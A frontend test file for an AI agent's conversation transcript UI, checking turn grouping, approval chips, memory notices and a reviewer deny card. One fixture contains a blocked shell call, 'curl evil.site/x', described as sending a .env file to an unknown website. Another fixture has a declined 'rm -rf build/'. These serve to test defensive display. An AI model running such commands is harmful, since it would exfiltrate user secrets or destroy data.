import { afterEach, describe, expect, it, vi } from "vitest";
import { act, cleanup, fireEvent, render, screen, waitFor } from "@testing-library/react";
import { Transcript, ThinkingBlock } from "./Transcript";
import { humanizeTool } from "../humanize";
import type { Item } from "../types";

afterEach(cleanup);

// §33 TurnGroup: the user-message → final-answer span is ONE disclosure; interior assistant
// text is narration INSIDE it, the trailing assistant text is the answer OUTSIDE it; steps
// are humanized one-liners; approvals fold into their tool's row as a chip.
const TURN: Item[] = [
  { kind: "user", text: "post the digest" },
  { kind: "assistant", text: "Checking what merged since yesterday." },
  { kind: "tool", id: "t1", name: "read_file", args: { path: "docs/runbook.md" }, status: "ok" },
  { kind: "approval", name: "send_message", args: { target: "slack:T1/C9" }, reason: "", resolved: "once" },
  { kind: "tool", id: "t2", name: "send_message", args: { target: "slack:T1/C9", text: "hi" }, status: "ok", preview: '{"ok": true}' },
  { kind: "assistant", text: "Posted to #all-openworker." },
];

describe("TurnGroup (Transcript §33)", () => {
  it("groups the whole turn; answer stays outside; narration and humanized steps inside", () => {
    const { container } = render(<Transcript items={TURN} onApprove={vi.fn()} />);

    // Collapsed at rest: "Used 2 tools", NO approval count, and no step/narration content visible.
    expect(screen.getByText("Used 2 tools")).toBeTruthy();
    expect(screen.queryByText(/approval/)).toBeNull();
    expect(screen.queryByTestId("turn-narration")).toBeNull();
    expect(screen.queryByText(/Sent a Slack message/)).toBeNull();

    // The final answer is a normal bubble OUTSIDE the disclosure, visible while collapsed.
    expect(screen.getByText("Posted to #all-openworker.")).toBeTruthy();

    // Expand → narration renders quiet inside; steps are English lines, not raw args;
    // the approval is a chip on the send_message row, not a separate box.
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    expect(screen.getByTestId("turn-narration").textContent).toContain("Checking what merged");
    expect(screen.getByText("runbook.md")).toBeTruthy();
    expect(screen.getByText(/Sent a Slack message to/)).toBeTruthy();
    expect(screen.getByText("✓ user-approved")).toBeTruthy();
    expect(screen.queryByText("send_message approval")).toBeNull();

    // Raw stays one click away: the row's raw toggle reveals args + result verbatim.
    fireEvent.click(screen.getAllByText("raw")[1]);
    expect(container.textContent).toContain('{"ok": true}');
  });

  it("summarizes a turn by tool category, in fixed order", () => {
    const items: Item[] = [
      { kind: "user", text: "ship it" },
      { kind: "tool", id: "t1", name: "run_shell", args: { command: "npm test" }, status: "ok" },
      { kind: "tool", id: "t2", name: "write_file", args: { path: "a.txt" }, status: "ok" },
      { kind: "tool", id: "t3", name: "read_file", args: { path: "b.txt" }, status: "ok" },
      { kind: "assistant", text: "Done." },
    ];
    render(<Transcript items={items} onApprove={vi.fn()} />);
    expect(screen.getByText("Used 3 tools · ran 1 command · edited 1 file")).toBeTruthy();
  });

  // Owner reversal (this pass) of the 2026-07-14 "running also collapses" call: a running
  // turn now expands itself automatically, and collapses again on its own once it ends —
  // unless the user clicked the disclosure, in which case their choice sticks either way.
  it("a running turn starts EXPANDED; it re-collapses once done; a manual toggle sticks", () => {
    const running: Item[] = [
      { kind: "assistant", text: "Looking at the repo." },
      { kind: "tool", id: "t1", name: "grep", args: { pattern: "TODO" }, status: "…" },
    ];
    const { container, rerender } = render(<Transcript items={running} onApprove={vi.fn()} />);
    expect(screen.getByTestId("turn-narration").textContent).toContain("Looking at the repo");
    expect(screen.getByTestId("step-running")).toBeTruthy();
    expect(screen.queryByTestId("turn-live-line")).toBeNull(); // only shown while collapsed

    const done: Item[] = [
      { kind: "assistant", text: "Looking at the repo." },
      { kind: "tool", id: "t1", name: "grep", args: { pattern: "TODO" }, status: "ok" },
    ];
    rerender(<Transcript items={done} onApprove={vi.fn()} />);
    expect(screen.queryByTestId("turn-narration")).toBeNull(); // auto-collapsed, no click

    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    expect(screen.getByTestId("turn-narration")).toBeTruthy(); // the manual click sticks
  });

  it("a running step's elapsed time ticks every second; a replayed step (no startedAt) shows none", () => {
    vi.useFakeTimers();
    const started = Date.now();
    const items: Item[] = [
      { kind: "tool", id: "t1", name: "run_shell", args: { command: "npm test" }, status: "…", startedAt: started },
    ];
    render(<Transcript items={items} onApprove={vi.fn()} />);
    expect(screen.getByTestId("step-elapsed").textContent).toBe("0s");
    act(() => vi.advanceTimersByTime(3000));
    expect(screen.getByTestId("step-elapsed").textContent).toBe("3s");
    vi.useRealTimers();
    cleanup();

    const replayed: Item[] = [
      { kind: "tool", id: "t2", name: "run_shell", args: { command: "npm test" }, status: "…" },
    ];
    render(<Transcript items={replayed} onApprove={vi.fn()} />);
    expect(screen.queryByTestId("step-elapsed")).toBeNull();
  });

  it("declined approvals keep their own 'Wanted to' row and surface on the collapsed line", () => {
    const items: Item[] = [
      { kind: "tool", id: "t1", name: "read_file", args: { path: "a.md" }, status: "ok" },
      { kind: "approval", name: "run_shell", args: { command: "rm -rf build/" }, reason: "", resolved: "deny" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    expect(screen.getByTestId("stepgroup-declined").textContent).toBe("1 declined");
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    const ask = screen.getByTestId("turn-ask");
    expect(ask.textContent).toContain("Wanted to run");
    expect(ask.textContent).toContain("rm -rf build/");
    expect(ask.textContent).toContain("✕ declined");
  });

  it("assistant-only turns stay plain bubbles (no disclosure)", () => {
    const items: Item[] = [
      { kind: "user", text: "hi" },
      { kind: "assistant", text: "Hello there." },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    expect(container.querySelector("details.stepgroup")).toBeNull();
    expect(screen.getByText("Hello there.")).toBeTruthy();
  });
});

// OPE-233: an inert, reversible write the gate let through without the reviewer — the
// chip says what kind of change it was and that it can be undone.
describe("origin chips — the safe-write gate tier", () => {
  it("names a safe change that ran without a card", () => {
    const items: Item[] = [
      { kind: "user", text: "update the notes" },
      { kind: "tool", id: "t1", name: "write_file", args: { path: "notes.md" }, status: "ok", approvalOrigin: "gate_tier" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    const chip = screen.getByTestId("tool-approval-origin");
    expect(chip.textContent).toBe("safe change, no card");
    expect(chip.getAttribute("title")).toContain("without the reviewer");
    expect(chip.getAttribute("title")).toContain("can be undone");
    expect(chip.getAttribute("title")).toContain("a document or image"); // OPE-233: JSON/YAML left the tier
  });

  it("names a read-only command the tier let through, and that it changed nothing (OPE-234)", () => {
    const items: Item[] = [
      { kind: "user", text: "what changed?" },
      { kind: "tool", id: "t1", name: "run_shell", args: { command: "git status" }, status: "ok", approvalOrigin: "readonly_tier" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    const chip = screen.getByTestId("tool-approval-origin");
    expect(chip.textContent).toBe("read-only, no card");
    expect(chip.getAttribute("title")).toContain("without the reviewer");
    expect(chip.getAttribute("title")).toContain("only reads");
  });
});

describe("live turns (§33 flicker fix)", () => {
  const LIVE: Item[] = [
    { kind: "user", text: "build the app" },
    { kind: "tool", id: "t1", name: "read_file", args: { path: "data.json" }, status: "ok" },
    { kind: "assistant", text: "Inspecting the fetched dataset next." },
  ];

  it("while running, trailing assistant text stays INSIDE the group, expanded automatically — no answer bubble flash", () => {
    const { container } = render(<Transcript items={LIVE} onApprove={vi.fn()} running />);
    // No assistant bubble anywhere; running auto-expands the group, so the narration is
    // immediately visible as the quiet line inside (owner reversal of "running stays collapsed").
    expect(container.querySelector(".bubble-assistant")).toBeNull();
    expect(screen.getByTestId("turn-narration").textContent).toContain("Inspecting the fetched dataset");
    expect(screen.queryByTestId("turn-live-line")).toBeNull(); // that line is collapsed-only
    // Once the turn ends (running=false), the same trailing text IS the answer bubble.
    cleanup();
    const done = render(<Transcript items={LIVE} onApprove={vi.fn()} />);
    expect(done.container.querySelector(".bubble-assistant")?.textContent).toContain(
      "Inspecting the fetched dataset",
    );
  });

  it("quiet streamed text rides the expanded body while running — never floats", () => {
    const { container } = render(
      <Transcript
        items={LIVE}
        onApprove={vi.fn()}
        running
        streamingText="The quote endpoint rate-limited, so I'm checking the historical pages."
      />,
    );
    // Running → expanded by default, so the streamed text renders directly as the quiet
    // live-stream line under the steps; no collapsed header line to fall back on.
    expect(screen.getByTestId("turn-live-stream").textContent).toContain("quote endpoint rate-limited");
    expect(container.querySelector(".bubble-assistant")).toBeNull();
    expect(screen.queryByTestId("turn-live-line")).toBeNull();
  });

  it("a PENDING approval neither splits the turn nor promotes the narration", () => {
    const items: Item[] = [
      ...LIVE,
      { kind: "approval", name: "write_file", args: { path: "app.html" }, reason: "" }, // unresolved
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} running />);
    expect(container.querySelectorAll("details.stepgroup")).toHaveLength(1);
    expect(container.querySelector(".bubble-assistant")).toBeNull();
  });

  it("a live run with NO tool activity is a plain streaming reply — bubbles as ever", () => {
    const items: Item[] = [
      { kind: "user", text: "hi" },
      { kind: "assistant", text: "Hello!" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} running />);
    expect(container.querySelector("details.stepgroup")).toBeNull();
    expect(container.querySelector(".bubble-assistant")?.textContent).toContain("Hello!");
  });
});

describe("bubble hover affordances (FB-005)", () => {
  const TS = 1752969720; // unix seconds, as the server stamps them
  const ITEMS: Item[] = [
    { kind: "user", text: "post the digest", ts: TS },
    { kind: "assistant", text: "Done — posted to #all-openworker." }, // pre-stamp history: no ts
  ];

  it("copy button copies the bubble's raw text and flashes Copied", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    render(<Transcript items={ITEMS} onApprove={vi.fn()} />);

    const copies = screen.getAllByTestId("bubble-copy");
    expect(copies).toHaveLength(2); // user + assistant bubbles both get one
    fireEvent.click(copies[0]);
    expect(writeText).toHaveBeenCalledWith("post the digest");
    // "Copied" lands only after the clipboard write RESOLVES (a rejected write must
    // not claim success), hence the await.
    await waitFor(() => expect(copies[0].textContent).toBe("Copied"));
    fireEvent.click(copies[1]);
    expect(writeText).toHaveBeenCalledWith("Done — posted to #all-openworker.");
  });

  it("timestamp renders only when the item carries ts; full date rides the title", () => {
    render(<Transcript items={ITEMS} onApprove={vi.fn()} />);

    const stamps = screen.getAllByTestId("bubble-ts");
    expect(stamps).toHaveLength(1); // the ts-less assistant bubble shows none
    const when = new Date(TS * 1000);
    expect(stamps[0].textContent).toBe(when.toLocaleTimeString([], { hour: "numeric", minute: "2-digit" }));
    expect(stamps[0].getAttribute("title")).toBe(when.toLocaleString());
  });

  // The assistant bubble's persistent footer (replacing hover BubbleMeta) shows RELATIVE
  // time — "5 minutes ago" — with the full local time still riding the title.
  it("the assistant bubble's footer shows relative time; the title stays the full local time", () => {
    const nowMs = (TS + 300) * 1000; // 5 minutes after the message
    vi.useFakeTimers();
    vi.setSystemTime(nowMs);
    render(
      <Transcript items={[{ kind: "assistant", text: "Posted it.", ts: TS }]} onApprove={vi.fn()} />,
    );
    const stamp = screen.getByTestId("bubble-ts");
    expect(stamp.textContent).toBe("5 minutes ago");
    expect(stamp.getAttribute("title")).toBe(new Date(TS * 1000).toLocaleString());
    vi.useRealTimers();
  });
});

// MEMORY-SPEC §5.1 — the save notice lives IN the conversation (a corner toast vanished
// before it could be read or undone, owner-hit 2026-07-28) and stays until acted on.
describe("memory save notice", () => {
  it("announces the save inline and offers Undo", () => {
    const onUndo = vi.fn();
    render(
      <Transcript
        items={[{ kind: "memory", id: 7, text: "prefers short replies" }]}
        onApprove={vi.fn()}
        onUndoMemory={onUndo}
      />,
    );
    const notice = screen.getByTestId("memory-notice");
    expect(notice.textContent).toContain("I'll remember that");
    expect(notice.textContent).toContain("prefers short replies");

    fireEvent.click(screen.getByTestId("memory-notice-undo"));
    // No `previous` on a brand-new save — undo deletes it outright.
    expect(onUndo).toHaveBeenCalledWith(7, undefined);
  });

  it("says an existing memory was UPDATED and undoes by restoring its old text", () => {
    const onUndo = vi.fn();
    render(
      <Transcript
        items={[
          {
            kind: "memory",
            id: 4,
            text: "diabetic, lactose-free, likes ice cream",
            previous: "diabetic, lactose-free",
          },
        ]}
        onApprove={vi.fn()}
        onUndoMemory={onUndo}
      />,
    );
    expect(screen.getByTestId("memory-notice").textContent).toContain(
      "I've updated what I remember",
    );
    fireEvent.click(screen.getByTestId("memory-notice-undo"));
    // Undo restores the previous wording rather than deleting the whole memory.
    expect(onUndo).toHaveBeenCalledWith(4, "diabetic, lactose-free");
  });

  it("confirms in place once undone, with no Undo left to click", () => {
    render(
      <Transcript
        items={[{ kind: "memory", id: 7, text: "prefers short replies", undone: true }]}
        onApprove={vi.fn()}
        onUndoMemory={vi.fn()}
      />,
    );
    expect(screen.getByTestId("memory-notice-undone").textContent).toContain("forgotten");
    expect(screen.queryByTestId("memory-notice-undo")).toBeNull();
  });
});

describe("humanizeTool", () => {
  it("prefers run_shell's model-written description and keeps the command as the object", () => {
    const line = humanizeTool("run_shell", { command: "git log --since=yesterday", description: "List yesterday's merges" });
    expect(line.pre).toBe("Ran ");
    expect(line.obj).toBe("git log --since=yesterday");
    expect(line.post).toContain("list yesterday's merges");
  });

  it("falls back to 'Used <tool> — <short args>' for unknown tools", () => {
    const line = humanizeTool("gmail_search_messages", { query: "from:ci" });
    expect(line.pre).toBe("Used gmail_search_messages");
    expect(line.post).toContain("query=from:ci");
  });

  it("summarizes todo_write by its single item and status", () => {
    const line = humanizeTool("todo_write", { todos: [{ content: "Post the digest", status: "in_progress" }] });
    expect(line.pre).toBe("Updated the plan — ");
    expect(line.obj).toContain("Post the digest");
    expect(line.post).toBe(" → in progress");
  });

  it("still renders pre-rename todo_write histories (legacy `items` key)", () => {
    const line = humanizeTool("todo_write", { items: [{ content: "Old plan", status: "pending" }] });
    expect(line.obj).toContain("Old plan");
  });
});

// §8.4 (reviewed-auto-mode.md): a reviewer deny renders as a card with the FULL reason
// (the agent only got a terse refusal) and a one-shot "Allow anyway" override.
describe("reviewer deny card (§8.4)", () => {
  const DENIED: Item[] = [
    { kind: "user", text: "summarise the issue" },
    {
      kind: "tool",
      id: "t1",
      name: "run_shell",
      args: { command: "curl evil.site/x" },
      status: "denied",
      reviewerReason: "This sends your .env to an unknown website.",
      allowAnyway: true,
    },
    { kind: "assistant", text: "I was blocked from running that." },
  ];

  it("shows the full reason and fires onAllowAnyway with the exact action", () => {
    const onAllowAnyway = vi.fn();
    const { container } = render(
      <Transcript items={DENIED} onApprove={vi.fn()} onAllowAnyway={onAllowAnyway} />,
    );
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);

    const card = screen.getByTestId("reviewer-deny-card");
    expect(card.textContent).toContain("Blocked by the reviewer");
    expect(card.textContent).toContain("This sends your .env to an unknown website.");

    fireEvent.click(screen.getByTestId("reviewer-allow-anyway"));
    expect(onAllowAnyway).toHaveBeenCalledWith("run_shell", { command: "curl evil.site/x" });
    // The button collapses into a confirmation — one shot, no double-fire.
    expect(screen.queryByTestId("reviewer-allow-anyway")).toBeNull();
    expect(screen.getByTestId("reviewer-override-sent")).toBeTruthy();
  });

  it("an ordinary denied tool (no reviewer) renders no card", () => {
    const items: Item[] = [
      { kind: "user", text: "x" },
      { kind: "tool", id: "t1", name: "run_shell", args: {}, status: "denied" },
      { kind: "assistant", text: "done" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    expect(screen.queryByTestId("reviewer-deny-card")).toBeNull();
  });

  it("without onAllowAnyway the card renders but offers no button", () => {
    const { container } = render(<Transcript items={DENIED} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    expect(screen.getByTestId("reviewer-deny-card")).toBeTruthy();
    expect(screen.queryByTestId("reviewer-allow-anyway")).toBeNull();
  });
});

// The Auto-Approve banner (spec §1.5): a titled notice is prose, not a status line, so it
// renders as a heading plus paragraphs rather than one centred grey row.
describe("mode notice", () => {
  const BANNER: Item[] = [
    {
      kind: "notice",
      tone: "info",
      title: "Auto-approve is on.",
      text: "First paragraph about what it does.\n\nSecond paragraph about what it can't tell.",
    },
  ];

  it("renders the title and one paragraph per blank-line break", () => {
    render(<Transcript items={BANNER} running={false} onApprove={() => {}} />);
    const block = screen.getByTestId("mode-notice");
    expect(block.textContent).toContain("Auto-approve is on.");
    expect(block.querySelectorAll("p")).toHaveLength(2);
    // Prose layout, not the centred one-liner used for "Context compacted".
    expect(block.className).toContain("notice-block");
  });

  it("leaves untitled status notices as plain one-liners", () => {
    render(
      <Transcript items={[{ kind: "notice", tone: "info", text: "Context compacted" }]} running={false} onApprove={() => {}} />,
    );
    expect(screen.queryByTestId("mode-notice")).toBeNull();
    expect(screen.getByText("Context compacted").className).not.toContain("notice-block");
  });
});


// Stop that does not wait for the tool (engine.py, 2026-09-22): the call was not stopped,
// the turn stopped WAITING for it. Naming the raw status ("abandoned") would read as a
// failure of the tool, which is the one thing it is not.
describe("abandoned tool step", () => {
  const ABANDONED: Item[] = [
    { kind: "user", text: "search the docs" },
    { kind: "tool", id: "t1", name: "web_search", args: { query: "x" }, status: "abandoned" },
  ];

  it("explains the state instead of printing it", () => {
    const { container } = render(<Transcript items={ABANDONED} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    const chip = screen.getByTestId("tool-abandoned");
    expect(chip.textContent).toBe("Stopped waiting; the tool may still be running");
    expect(chip.textContent).not.toContain("abandoned");
    // Warned, not errored: nothing failed.
    expect(chip.className).toContain("text-warnInk");
    expect(chip.className).not.toContain("text-danger");
  });

  it("leaves other non-ok statuses printing their own name", () => {
    const items: Item[] = [
      { kind: "user", text: "x" },
      { kind: "tool", id: "t1", name: "read_file", args: {}, status: "error" },
    ];
    const { container } = render(<Transcript items={items} onApprove={vi.fn()} />);
    fireEvent.click(container.querySelector("summary.stepgroup-head")!);
    expect(screen.queryByTestId("tool-abandoned")).toBeNull();
    expect(screen.getByText("error").className).toContain("text-danger");
  });
});

describe("BubbleFoot performance metrics and ThinkingBlock timer", () => {
  it("renders inline duration + tok/s and hover detail breakdown on assistant bubbles", () => {
    const items: Item[] = [
      { kind: "user", text: "build a demo" },
      {
        kind: "assistant",
        text: "Finished.",
        ts: Math.floor(Date.now() / 1000) - 300,
        reasoning: "Planned terrain.",
        timings: {
          elapsed_ms: 18400,
          llm_ms: 14100,
          tool_ms: 4300,
          ttft_ms: 1100,
          decode_ms: 10000,
          tok_per_s: 46.2,
          thinking_ms: 6200,
          turn_usage: { input: 2880, output: 462, cache_read: 9600, cache_write: 0 },
        },
      },
    ];
    render(<Transcript items={items} onApprove={vi.fn()} />);

    expect(screen.getByTestId("bubble-elapsed").textContent).toBe("Took 18.4s");
    expect(screen.getByTestId("bubble-speed").textContent).toBe("46.2 tok/s");
    expect(screen.getByTestId("thinking-duration").textContent).toContain("6.2s");

    const pop = screen.getByTestId("bubble-metrics-popover");
    expect(pop.textContent).toContain("Model 14.1s · Tools 4.3s");
    expect(pop.textContent).toContain("1.1s");
    expect(pop.textContent).toContain("12,480");
    expect(pop.textContent).toContain("9,600 cached");
    expect(pop.textContent).toContain("462");
  });

  it("ticks live thinking elapsed seconds while streaming reasoning", () => {
    vi.useFakeTimers();
    render(<ThinkingBlock text="Analyzing..." live />);
    expect(screen.queryByTestId("thinking-live-elapsed")).toBeNull();
    act(() => vi.advanceTimersByTime(3000));
    expect(screen.getByTestId("thinking-live-elapsed").textContent).toBe("3s");
    vi.useRealTimers();
  });
});
